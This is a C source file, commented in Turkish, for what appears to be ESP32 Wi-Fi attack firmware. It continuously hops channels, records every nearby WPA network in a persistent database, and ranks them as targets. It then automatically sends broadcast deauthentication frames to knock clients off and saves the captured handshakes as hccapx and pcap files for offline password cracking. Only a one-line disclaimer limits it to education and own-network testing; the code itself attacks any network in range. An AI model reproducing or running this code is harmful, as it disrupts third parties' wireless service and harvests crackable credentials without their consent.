/**
 * @file smart_monitor.c
 * @brief Akıllı pasif izleme ve otomatik fırsat yakalama implementasyonu
 * 
 * Bu modül sürekli olarak tüm Wi-Fi kanallarını izler, handshake fırsatlarını
 * tespit eder ve anında müdahale eder.
 * 
 * Sadece eğitim ve kendi ağ testi amaçlıdır.
 */

#include "smart_monitor.h"
#include "attack_method.h"
#include "attack_handshake.h"
#include "wifi_controller.h"
#include "frame_analyzer.h"
#include "pcap_serializer.h"
#include "hccapx_serializer.h"
#include "storage_manager.h"
#include "wsl_bypasser.h"

#define LOG_LOCAL_LEVEL ESP_LOG_VERBOSE
#include "esp_log.h"
#include "esp_err.h"
#include "esp_event.h"
#include "esp_timer.h"
#include "esp_partition.h"
#include "nvs_flash.h"
#include "nvs.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/semphr.h"
#include <string.h>
#include <stdio.h>

static const char* TAG = "smart_monitor";

// ============ GLOBAL DEGISKENLER ============
static network_database_t g_network_db;
static monitor_status_t g_monitor_status;
static TaskHandle_t g_monitor_task_handle = NULL;
static TaskHandle_t g_attack_task_handle = NULL;
static SemaphoreHandle_t g_db_mutex = NULL;
static esp_timer_handle_t g_channel_timer = NULL;
static esp_timer_handle_t g_save_timer = NULL;

static bool g_monitor_running = false;
static bool g_auto_attack = false;

// Kanal gezme sırası (en yaygın kanallar önce)
static const uint8_t CHANNEL_HOP_SEQUENCE[] = {1, 6, 11, 3, 9, 13, 2, 5, 7, 10, 4, 8, 12, 14};
static const uint8_t CHANNEL_HOP_COUNT = sizeof(CHANNEL_HOP_SEQUENCE) / sizeof(CHANNEL_HOP_SEQUENCE[0]);

// ============ FORWARD DECLARATIONS ============
static void monitor_task(void* pvParameters);
static void attack_task(void* pvParameters);
static void channel_timer_callback(void* arg);
static void save_timer_callback(void* arg);
static void frame_capture_callback(void* args, esp_event_base_t event_base, int32_t event_id, void* event_data);
static void switch_to_next_channel(void);
static void calculate_priority_scores(void);
static int16_t find_or_create_record(const uint8_t* bssid);
static void save_db_to_nvs(void);
static void load_db_from_nvs(void);

// ============ BASLATMA VE DURDURMA ============

void smart_monitor_init(bool auto_attack) {
    ESP_LOGI(TAG, "Initializing smart monitor (auto_attack=%d)...", auto_attack);
    
    memset(&g_network_db, 0, sizeof(g_network_db));
    memset(&g_monitor_status, 0, sizeof(g_monitor_status));
    
    g_auto_attack = auto_attack;
    g_monitor_status.channel_dwell_time_ms = 250; // 250ms per channel
    g_monitor_status.auto_attack_enabled = auto_attack;
    
    // Mutex oluştur
    g_db_mutex = xSemaphoreCreateMutex();
    
    // NVS'i başlat
    esp_err_t ret = nvs_flash_init();
    if (ret == ESP_ERR_NVS_NO_FREE_PAGES || ret == ESP_ERR_NVS_NEW_VERSION_FOUND) {
        ESP_ERROR_CHECK(nvs_flash_erase());
        ret = nvs_flash_init();
    }
    ESP_ERROR_CHECK(ret);
    
    // Veritabanını yükle
    network_db_init();
    
    // Timer'ları oluştur
    const esp_timer_create_args_t channel_timer_args = {
        .callback = &channel_timer_callback,
        .name = "channel_hop"
    };
    ESP_ERROR_CHECK(esp_timer_create(&channel_timer_args, &g_channel_timer));
    
    const esp_timer_create_args_t save_timer_args = {
        .callback = &save_timer_callback,
        .name = "db_save"
    };
    ESP_ERROR_CHECK(esp_timer_create(&save_timer_args, &g_save_timer));
    
    // Frame capture callback'i kaydet
    ESP_ERROR_CHECK(esp_event_handler_register(FRAME_ANALYZER_EVENTS, 
                                               DATA_FRAME_EVENT_EAPOLKEY_FRAME, 
                                               &frame_capture_callback, NULL));
    
    ESP_LOGI(TAG, "Smart monitor initialized");
    ESP_LOGI(TAG, "Database: %d networks, %d handshakes, %d PMKIDs", 
             g_network_db.header.record_count,
             g_network_db.header.total_handshakes,
             g_network_db.header.total_pmkids);
}

void smart_monitor_start(void) {
    if (g_monitor_running) {
        ESP_LOGW(TAG, "Monitor already running");
        return;
    }
    
    ESP_LOGI(TAG, "Starting smart monitor...");
    g_monitor_running = true;
    g_monitor_status.state = MONITOR_STATE_SCANNING;
    g_monitor_status.start_time = esp_timer_get_time() / 1000000;
    
    // Monitor task'ı başlat
    xTaskCreate(monitor_task, "smart_monitor", 8192, NULL, 5, &g_monitor_task_handle);
    
    // Otomatik saldırı task'ı (eğer etkinse)
    if (g_auto_attack) {
        xTaskCreate(attack_task, "smart_attack", 8192, NULL, 4, &g_attack_task_handle);
    }
    
    // Kanal timer'ını başlat
    esp_timer_start_periodic(g_channel_timer, g_monitor_status.channel_dwell_time_ms * 1000);
    
    // Otomatik kaydetme timer'ı (her 60 saniye)
    esp_timer_start_periodic(g_save_timer, 60 * 1000000);
    
    ESP_LOGI(TAG, "Smart monitor started");
}

void smart_monitor_stop(void) {
    if (!g_monitor_running) {
        return;
    }
    
    ESP_LOGI(TAG, "Stopping smart monitor...");
    g_monitor_running = false;
    
    // Timer'ları durdur
    esp_timer_stop(g_channel_timer);
    esp_timer_stop(g_save_timer);
    
    // Task'ları durdur
    if (g_monitor_task_handle) {
        vTaskDelete(g_monitor_task_handle);
        g_monitor_task_handle = NULL;
    }
    
    if (g_attack_task_handle) {
        vTaskDelete(g_attack_task_handle);
        g_attack_task_handle = NULL;
    }
    
    // Sniffer'ı durdur
    wifictl_sniffer_stop();
    
    // Veritabanını kaydet
    network_db_save();
    
    g_monitor_status.state = MONITOR_STATE_IDLE;
    ESP_LOGI(TAG, "Smart monitor stopped");
}

// ============ MONITOR TASK ============

static void monitor_task(void* pvParameters) {
    ESP_LOGI(TAG, "Monitor task started");
    
    // Sniffer'ı başlat
    wifictl_sniffer_filter_frame_types(true, true, true); // Data + Mgmt + Ctrl
    wifictl_sniffer_start(1); // İlk kanaldan başla
    g_monitor_status.current_channel = 1;
    
    while (g_monitor_running) {
        // Periyodik olarak AP taraması yap
        static uint32_t last_scan = 0;
        uint32_t now = esp_timer_get_time() / 1000000;
        
        if (now - last_scan > 30) { // Her 30 saniyede bir tarama
            ESP_LOGD(TAG, "Periodic AP scan...");
            wifictl_scan_nearby_aps();
            
            const wifictl_ap_records_t* records = wifictl_get_ap_records();
            for (uint16_t i = 0; i < records->count; i++) {
                if (records->records[i].authmode != WIFI_AUTH_OPEN &&
                    records->records[i].authmode != WIFI_AUTH_WEP) {
                    network_db_add_or_update(&records->records[i]);
                }
            }
            
            last_scan = now;
            
            // Sniffer'ı yeniden başlat (tarama sonrası kanal sıfırlanır)
            wifictl_sniffer_start(g_monitor_status.current_channel);
        }
        
        // Öncelik skorlarını güncelle
        calculate_priority_scores();
        
        vTaskDelay(pdMS_TO_TICKS(100));
    }
    
    vTaskDelete(NULL);
}

// ============ ATTACK TASK ============

static void attack_task(void* pvParameters) {
    ESP_LOGI(TAG, "Auto-attack task started");
    
    while (g_monitor_running && g_auto_attack) {
        // En yüksek öncelikli hedefi bul
        network_record_t* target = network_db_get_top_priority_target();
        
        if (target != NULL && target->status != NW_STATUS_HAVE_HANDSHAKE &&
            target->status != NW_STATUS_HAVE_PMKID) {
            
            ESP_LOGI(TAG, "Auto-attacking: %s (priority: %d)", 
                     target->ssid, target->priority_score);
            
            // Hedef kanala geç
            smart_monitor_set_target_channel(target->channel);
            
            // Saldırı yap
            smart_attack_network(target, 20);
            
            // Kanal gezmesine geri dön
            smart_monitor_set_target_channel(0);
        }
        
        vTaskDelay(pdMS_TO_TICKS(1000));
    }
    
    vTaskDelete(NULL);
}

// ============ TIMER CALLBACKS ============

static void channel_timer_callback(void* arg) {
    if (g_monitor_status.target_channel == 0) {
        // Tüm kanallarda gez
        switch_to_next_channel();
    }
}

static void save_timer_callback(void* arg) {
    network_db_save();
    ESP_LOGD(TAG, "Database auto-saved");
}

static void switch_to_next_channel(void) {
    static uint8_t hop_index = 0;
    
    hop_index = (hop_index + 1) % CHANNEL_HOP_COUNT;
    uint8_t new_channel = CHANNEL_HOP_SEQUENCE[hop_index];
    
    if (new_channel != g_monitor_status.current_channel) {
        g_monitor_status.current_channel = new_channel;
        g_monitor_status.last_channel_switch = esp_timer_get_time() / 1000;
        
        wifictl_sniffer_stop();
        wifictl_sniffer_start(new_channel);
        
        ESP_LOGV(TAG, "Channel hop: %d", new_channel);
    }
}

// ============ FRAME CAPTURE CALLBACK ============

static void frame_capture_callback(void* args, esp_event_base_t event_base, 
                                   int32_t event_id, void* event_data) {
    wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)event_data;
    
    ESP_LOGI(TAG, "EAPOL frame captured! RSSI: %d", pkt->rx_ctrl.rssi);
    
    // BSSID'yi çıkar
    uint8_t* bssid = &pkt->payload[10]; // From DS/To DS'e göre değişir
    
    xSemaphoreTake(g_db_mutex, portMAX_DELAY);
    
    int16_t idx = find_or_create_record(bssid);
    if (idx >= 0) {
        network_record_t* record = &g_network_db.records[idx];
        
        // Handshake'i kaydet
        pcap_serializer_append_frame(pkt->payload, pkt->rx_ctrl.sig_len, 
                                     pkt->rx_ctrl.timestamp);
        hccapx_serializer_add_frame((data_frame_t*)pkt->payload);
        
        // Veritabanını güncelle
        record->status = NW_STATUS_HAVE_HANDSHAKE;
        record->last_success = esp_timer_get_time() / 1000000;
        record->success_count++;
        g_network_db.header.total_handshakes++;
        g_monitor_status.handshakes_captured++;
        
        // Dosyaya kaydet
        char filename[64];
        snprintf(filename, sizeof(filename), "%s_%02X%02X%02X.hccapx",
                 record->ssid, record->bssid[3], record->bssid[4], record->bssid[5]);
        strncpy(record->handshake_file, filename, sizeof(record->handshake_file) - 1);
        
        storage_manager_save_handshake(record->ssid, record->bssid);
        
        ESP_LOGI(TAG, "Handshake saved for: %s", record->ssid);
    }
    
    xSemaphoreGive(g_db_mutex);
}

// ============ AĞ VERITABANI FONKSIYONLARI ============

void network_db_init(void) {
    ESP_LOGI(TAG, "Initializing network database...");
    
    load_db_from_nvs();
    
    if (g_network_db.header.magic != NETWORK_DB_MAGIC) {
        ESP_LOGI(TAG, "Creating new database...");
        memset(&g_network_db, 0, sizeof(g_network_db));
        g_network_db.header.magic = NETWORK_DB_MAGIC;
        g_network_db.header.version = NETWORK_DB_VERSION;
        g_network_db.header.record_count = 0;
        g_network_db.header.last_updated = esp_timer_get_time() / 1000000;
    }
}

void network_db_save(void) {
    ESP_LOGD(TAG, "Saving database to NVS...");
    save_db_to_nvs();
}

static void save_db_to_nvs(void) {
    nvs_handle_t handle;
    esp_err_t err = nvs_open("network_db", NVS_READWRITE, &handle);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "Failed to open NVS: %s", esp_err_to_name(err));
        return;
    }
    
    g_network_db.header.last_updated = esp_timer_get_time() / 1000000;
    
    err = nvs_set_blob(handle, "database", &g_network_db, sizeof(g_network_db));
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "Failed to write database: %s", esp_err_to_name(err));
    } else {
        nvs_commit(handle);
        ESP_LOGD(TAG, "Database saved (%d records)", g_network_db.header.record_count);
    }
    
    nvs_close(handle);
}

static void load_db_from_nvs(void) {
    nvs_handle_t handle;
    esp_err_t err = nvs_open("network_db", NVS_READONLY, &handle);
    if (err != ESP_OK) {
        ESP_LOGW(TAG, "No existing database found");
        return;
    }
    
    size_t size = sizeof(g_network_db);
    err = nvs_get_blob(handle, "database", &g_network_db, &size);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "Failed to read database: %s", esp_err_to_name(err));
    } else {
        ESP_LOGI(TAG, "Database loaded (%d records)", g_network_db.header.record_count);
    }
    
    nvs_close(handle);
}

int16_t network_db_add_or_update(const wifi_ap_record_t* ap_record) {
    if (ap_record == NULL) return -1;
    
    xSemaphoreTake(g_db_mutex, portMAX_DELAY);
    
    int16_t idx = find_or_create_record(ap_record->bssid);
    
    if (idx >= 0) {
        network_record_t* record = &g_network_db.records[idx];
        
        // SSID güncelle (değişmiş olabilir)
        strncpy(record->ssid, (char*)ap_record->ssid, 32);
        record->ssid[32] = '\0';
        
        // Diğer bilgileri güncelle
        record->channel = ap_record->primary;
        record->authmode = ap_record->authmode;
        record->rssi = ap_record->rssi;
        
        // İlk görülme zamanını ayarla
        if (record->first_seen == 0) {
            record->first_seen = esp_timer_get_time() / 1000000;
            g_network_db.header.record_count++;
            g_monitor_status.networks_found++;
            ESP_LOGI(TAG, "New network discovered: %s (total: %d)", 
                     record->ssid, g_network_db.header.record_count);
        }
    }
    
    xSemaphoreGive(g_db_mutex);
    return idx;
}

static int16_t find_or_create_record(const uint8_t* bssid) {
    // Önce ara
    for (uint16_t i = 0; i < MAX_KNOWN_NETWORKS; i++) {
        if (memcmp(g_network_db.records[i].bssid, bssid, 6) == 0) {
            return i;
        }
    }
    
    // Bulunamadı, yeni kayıt oluştur
    for (uint16_t i = 0; i < MAX_KNOWN_NETWORKS; i++) {
        if (g_network_db.records[i].first_seen == 0) {
            memset(&g_network_db.records[i], 0, sizeof(network_record_t));
            memcpy(g_network_db.records[i].bssid, bssid, 6);
            g_network_db.records[i].status = NW_STATUS_UNKNOWN;
            return i;
        }
    }
    
    ESP_LOGW(TAG, "Database full!");
    return -1;
}

network_record_t* network_db_find_by_bssid(const uint8_t* bssid) {
    for (uint16_t i = 0; i < MAX_KNOWN_NETWORKS; i++) {
        if (memcmp(g_network_db.records[i].bssid, bssid, 6) == 0) {
            return &g_network_db.records[i];
        }
    }
    return NULL;
}

network_record_t* network_db_find_by_ssid(const char* ssid) {
    for (uint16_t i = 0; i < MAX_KNOWN_NETWORKS; i++) {
        if (strcmp(g_network_db.records[i].ssid, ssid) == 0) {
            return &g_network_db.records[i];
        }
    }
    return NULL;
}

void network_db_set_status(const uint8_t* bssid, network_status_t status) {
    xSemaphoreTake(g_db_mutex, portMAX_DELAY);
    
    network_record_t* record = network_db_find_by_bssid(bssid);
    if (record != NULL) {
        record->status = status;
        if (status == NW_STATUS_CAPTURING) {
            record->last_attempt = esp_timer_get_time() / 1000000;
            record->attempt_count++;
        }
    }
    
    xSemaphoreGive(g_db_mutex);
}

void network_db_record_handshake(const uint8_t* bssid, const char* filename) {
    xSemaphoreTake(g_db_mutex, portMAX_DELAY);
    
    network_record_t* record = network_db_find_by_bssid(bssid);
    if (record != NULL) {
        record->status = NW_STATUS_HAVE_HANDSHAKE;
        record->last_success = esp_timer_get_time() / 1000000;
        record->success_count++;
        strncpy(record->handshake_file, filename, sizeof(record->handshake_file) - 1);
        g_network_db.header.total_handshakes++;
    }
    
    xSemaphoreGive(g_db_mutex);
}

// ============ ONCELİK HESAPLAMA ============

static void calculate_priority_scores(void) {
    uint32_t now = esp_timer_get_time() / 1000000;
    
    for (uint16_t i = 0; i < MAX_KNOWN_NETWORKS; i++) {
        network_record_t* record = &g_network_db.records[i];
        if (record->first_seen == 0) continue;
        
        uint8_t score = 0;
        
        // Handshake yoksa yüksek öncelik
        if (record->status == NW_STATUS_UNKNOWN || 
            record->status == NW_STATUS_FAILED) {
            score += 50;
        }
        
        // Aktif client varsa bonus
        if (record->has_active_clients) {
            score += 30;
        }
        
        // Son denemeden uzun zaman geçtiyse
        if (record->last_attempt > 0) {
            uint32_t time_since = now - record->last_attempt;
            if (time_since > 300) { // 5 dakika
                score += 10;
            }
        }
        
        // Çok denenmişse düşük öncelik
        if (record->attempt_count > 5) {
            score -= 20;
        }
        
        // RSSI güçlüyse bonus
        if (record->rssi > -50) {
            score += 10;
        }
        
        record->priority_score = score;
    }
}

network_record_t* network_db_get_top_priority_target(void) {
    network_record_t* best = NULL;
    uint8_t best_score = 0;
    
    for (uint16_t i = 0; i < MAX_KNOWN_NETWORKS; i++) {
        network_record_t* record = &g_network_db.records[i];
        if (record->first_seen == 0) continue;
        
        // Sadece handshake'i olmayanları değerlendir
        if (record->status == NW_STATUS_HAVE_HANDSHAKE ||
            record->status == NW_STATUS_HAVE_PMKID) {
            continue;
        }
        
        if (record->priority_score > best_score) {
            best_score = record->priority_score;
            best = record;
        }
    }
    
    return best;
}

// ============ SALDIRI FONKSIYONLARI ============

bool smart_attack_network(network_record_t* record, uint8_t timeout_s) {
    if (record == NULL) return false;
    
    ESP_LOGI(TAG, "Attacking %s on channel %d...", record->ssid, record->channel);
    
    network_db_set_status(record->bssid, NW_STATUS_CAPTURING);
    
    // Hedef kanala geç
    wifictl_sniffer_stop();
    wifictl_sniffer_start(record->channel);
    
    // PCAP ve HCCAPX başlat
    pcap_serializer_init();
    hccapx_serializer_init((uint8_t*)record->ssid, strlen(record->ssid));
    
    // Frame analyzer başlat
    frame_analyzer_capture_start(SEARCH_HANDSHAKE, record->bssid);
    
    // AP record bul
    const wifictl_ap_records_t* ap_records = wifictl_get_ap_records();
    const wifi_ap_record_t* ap_record = NULL;
    
    for (uint16_t i = 0; i < ap_records->count; i++) {
        if (memcmp(ap_records->records[i].bssid, record->bssid, 6) == 0) {
            ap_record = &ap_records->records[i];
            break;
        }
    }
    
    if (ap_record == NULL) {
        ESP_LOGW(TAG, "AP record not found for %s", record->ssid);
        network_db_set_status(record->bssid, NW_STATUS_FAILED);
        return false;
    }
    
    // Broadcast deauth başlat
    attack_method_broadcast(ap_record, 3);
    
    // Bekle ve kontrol et
    uint32_t start = esp_timer_get_time();
    bool success = false;
    
    while ((esp_timer_get_time() - start) < (timeout_s * 1000000)) {
        const attack_status_t* status = attack_get_status();
        if (status->state == FINISHED && status->content_size > 0) {
            success = true;
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(100));
    }
    
    // Temizlik
    attack_method_broadcast_stop();
    frame_analyzer_capture_stop();
    
    if (success) {
        ESP_LOGI(TAG, "Handshake captured for %s!", record->ssid);
    } else {
        ESP_LOGW(TAG, "Failed to capture handshake for %s", record->ssid);
        network_db_set_status(record->bssid, NW_STATUS_FAILED);
    }
    
    return success;
}

void smart_attack_on_client_activity(const uint8_t* bssid) {
    if (!g_auto_attack) return;
    
    network_record_t* record = network_db_find_by_bssid(bssid);
    if (record == NULL) return;
    
    // Zaten handshake varsa atla
    if (record->status == NW_STATUS_HAVE_HANDSHAKE ||
        record->status == NW_STATUS_HAVE_PMKID) {
        return;
    }
    
    // Son denemeden çok kısa süre geçtiyse atla
    uint32_t now = esp_timer_get_time() / 1000000;
    if (record->last_attempt > 0 && (now - record->last_attempt) < 60) {
        return;
    }
    
    ESP_LOGI(TAG, "Client activity detected on %s, attacking!", record->ssid);
    
    // Hızlı saldırı
    smart_attack_network(record, 15);
}

void smart_monitor_set_target_channel(uint8_t channel) {
    g_monitor_status.target_channel = channel;
    
    if (channel > 0) {
        // Belirli kanala odaklan
        esp_timer_stop(g_channel_timer);
        g_monitor_status.current_channel = channel;
        wifictl_sniffer_stop();
        wifictl_sniffer_start(channel);
        ESP_LOGI(TAG, "Focused on channel %d", channel);
    } else {
        // Kanal gezmesine geri dön
        esp_timer_start_periodic(g_channel_timer, g_monitor_status.channel_dwell_time_ms * 1000);
        ESP_LOGI(TAG, "Resumed channel hopping");
    }
}

// ============ DIGER FONKSIYONLAR ============

const monitor_status_t* smart_monitor_get_status(void) {
    return &g_monitor_status;
}

const network_database_t* network_db_get_all(void) {
    return &g_network_db;
}

void network_db_get_stats(uint16_t* total_networks, uint16_t* with_handshake, 
                          uint16_t* with_pmkid, uint16_t* missing_handshake) {
    xSemaphoreTake(g_db_mutex, portMAX_DELAY);
    
    *total_networks = 0;
    *with_handshake = 0;
    *with_pmkid = 0;
    *missing_handshake = 0;
    
    for (uint16_t i = 0; i < MAX_KNOWN_NETWORKS; i++) {
        if (g_network_db.records[i].first_seen == 0) continue;
        
        (*total_networks)++;
        
        switch (g_network_db.records[i].status) {
            case NW_STATUS_HAVE_HANDSHAKE:
                (*with_handshake)++;
                break;
            case NW_STATUS_HAVE_PMKID:
                (*with_pmkid)++;
                break;
            case NW_STATUS_UNKNOWN:
            case NW_STATUS_FAILED:
                (*missing_handshake)++;
                break;
            default:
                break;
        }
    }
    
    xSemaphoreGive(g_db_mutex);
}

void network_db_clear(void) {
    xSemaphoreTake(g_db_mutex, portMAX_DELAY);
    memset(&g_network_db, 0, sizeof(g_network_db));
    g_network_db.header.magic = NETWORK_DB_MAGIC;
    g_network_db.header.version = NETWORK_DB_VERSION;
    xSemaphoreGive(g_db_mutex);
    
    network_db_save();
    ESP_LOGI(TAG, "Database cleared");
}

// ============ JSON FONKSIYONLARI ============

size_t network_db_to_json(char* buffer, size_t max_size) {
    xSemaphoreTake(g_db_mutex, portMAX_DELAY);
    
    int pos = 0;
    pos += snprintf(buffer + pos, max_size - pos, "{\n");
    pos += snprintf(buffer + pos, max_size - pos, "  \"magic\": %lu,\n", g_network_db.header.magic);
    pos += snprintf(buffer + pos, max_size - pos, "  \"version\": %lu,\n", g_network_db.header.version);
    pos += snprintf(buffer + pos, max_size - pos, "  \"record_count\": %lu,\n", g_network_db.header.record_count);
    pos += snprintf(buffer + pos, max_size - pos, "  \"total_handshakes\": %lu,\n", g_network_db.header.total_handshakes);
    pos += snprintf(buffer + pos, max_size - pos, "  \"total_pmkids\": %lu,\n", g_network_db.header.total_pmkids);
    pos += snprintf(buffer + pos, max_size - pos, "  \"last_updated\": %lu,\n", g_network_db.header.last_updated);
    pos += snprintf(buffer + pos, max_size - pos, "  \"networks\": [\n");
    
    uint16_t count = 0;
    for (uint16_t i = 0; i < MAX_KNOWN_NETWORKS && pos < max_size - 500; i++) {
        if (g_network_db.records[i].first_seen == 0) continue;
        
        network_record_t* r = &g_network_db.records[i];
        
        const char* status_str;
        switch (r->status) {
            case NW_STATUS_UNKNOWN: status_str = "unknown"; break;
            case NW_STATUS_PENDING: status_str = "pending"; break;
            case NW_STATUS_CAPTURING: status_str = "capturing"; break;
            case NW_STATUS_HAVE_HANDSHAKE: status_str = "have_handshake"; break;
            case NW_STATUS_HAVE_PMKID: status_str = "have_pmkid"; break;
            case NW_STATUS_FAILED: status_str = "failed"; break;
            case NW_STATUS_NO_CLIENTS: status_str = "no_clients"; break;
            default: status_str = "unknown";
        }
        
        pos += snprintf(buffer + pos, max_size - pos,
            "    {\n"
            "      \"ssid\": \"%s\",\n"
            "      \"bssid\": \"%02X:%02X:%02X:%02X:%02X:%02X\",\n"
            "      \"channel\": %d,\n"
            "      \"rssi\": %d,\n"
            "      \"status\": \"%s\",\n"
            "      \"priority\": %d,\n"
            "      \"attempts\": %d,\n"
            "      \"success\": %d,\n"
            "      \"has_file\": %s\n"
            "    }%s\n",
            r->ssid,
            r->bssid[0], r->bssid[1], r->bssid[2], r->bssid[3], r->bssid[4], r->bssid[5],
            r->channel, r->rssi, status_str, r->priority_score,
            r->attempt_count, r->success_count,
            (r->handshake_file[0] != '\0') ? "true" : "false",
            (count < g_network_db.header.record_count - 1) ? "," : "");
        
        count++;
    }
    
    pos += snprintf(buffer + pos, max_size - pos, "  ]\n}");
    
    xSemaphoreGive(g_db_mutex);
    return pos;
}

size_t monitor_status_to_json(char* buffer, size_t max_size) {
    const char* state_str;
    switch (g_monitor_status.state) {
        case MONITOR_STATE_IDLE: state_str = "idle"; break;
        case MONITOR_STATE_SCANNING: state_str = "scanning"; break;
        case MONITOR_STATE_MONITORING: state_str = "monitoring"; break;
        case MONITOR_STATE_CAPTURING: state_str = "capturing"; break;
        case MONITOR_STATE_HOPPING: state_str = "hopping"; break;
        default: state_str = "unknown";
    }
    
    return snprintf(buffer, max_size,
        "{\n"
        "  \"state\": \"%s\",\n"
        "  \"current_channel\": %d,\n"
        "  \"dwell_time_ms\": %lu,\n"
        "  \"networks_found\": %lu,\n"
        "  \"handshakes_captured\": %lu,\n"
        "  \"pmkids_captured\": %lu,\n"
        "  \"auto_attack\": %s,\n"
        "  \"uptime_seconds\": %lld\n"
        "}",
        state_str,
        g_monitor_status.current_channel,
        g_monitor_status.channel_dwell_time_ms,
        g_monitor_status.networks_found,
        g_monitor_status.handshakes_captured,
        g_monitor_status.pmkids_captured,
        g_monitor_status.auto_attack_enabled ? "true" : "false",
        (long long)((esp_timer_get_time() / 1000000) - g_monitor_status.start_time));
}
